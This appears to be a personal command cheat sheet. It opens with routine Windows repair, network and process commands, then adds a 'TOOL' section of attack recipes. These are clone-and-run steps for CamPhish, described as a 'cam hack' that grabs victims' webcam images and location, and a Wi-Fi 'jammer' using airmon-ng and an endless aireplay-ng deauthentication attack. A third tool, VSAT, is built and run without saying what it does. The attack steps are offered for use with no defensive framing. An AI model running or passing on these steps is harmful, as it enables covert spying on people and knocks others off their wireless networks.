# PC Utility & System Commands

## PC Uptime Check
`systeminfo | find "System Boot Time:"`

## System Repair & Health Check
- Run CMD as Administrator

`sfc /scannow`

`DISM /Online /Cleanup-Image /RestoreHealth`

`chkdsk /f /r`

`powercfg /energy`

## Network & Internet Troubleshooting
- Full network info

`ipconfig /all`

- Clear DNS cache

`ipconfig /flushdns`

- Reset winsock

`netsh winsock reset`

- Live ping test

`ping google.com -t`

- Active ports & connections

`netstat -ano`

## Hardware & System Info
`systeminfo`

`wmic diskdrive get model,status`

`driverquery`

## Process & Quick Utilities
- Running processes

`tasklist`

- Force close app

`taskkill /IM program_name.exe /F`

- Wipe free space

`cipher /w:C:`

- Shutdown timer (seconds)

`shutdown /s /t 3600`

- Cancel shutdown timer

`shutdown /a`

# TOOL
## 1 
Real time cam hack + exit location hack

git clone https://github.com/techchipnet/CamPhish

cd CamPhish

killall cloudflared

chmod +x camphish.sh

bash camphish.sh

## 2
wifi jammer 

sudo airmon-ng check kill

- monitor mode

```sudo airmon-ng start wlan number ```

- nearby network

```sudo airodump-ng wlan number ```

- lock wifi

```sudo iwconfig wlan number  channel number```

- deauth attack

```sudo aireplay-ng --deauth 0 -a bssid wlan number```

## 3
git clone --branch main https://github.com/MatrixTM26/VSAT.git

cd VSAT

go build -o vsat ./cmd/vsat

chmod +x vsat

./vsat
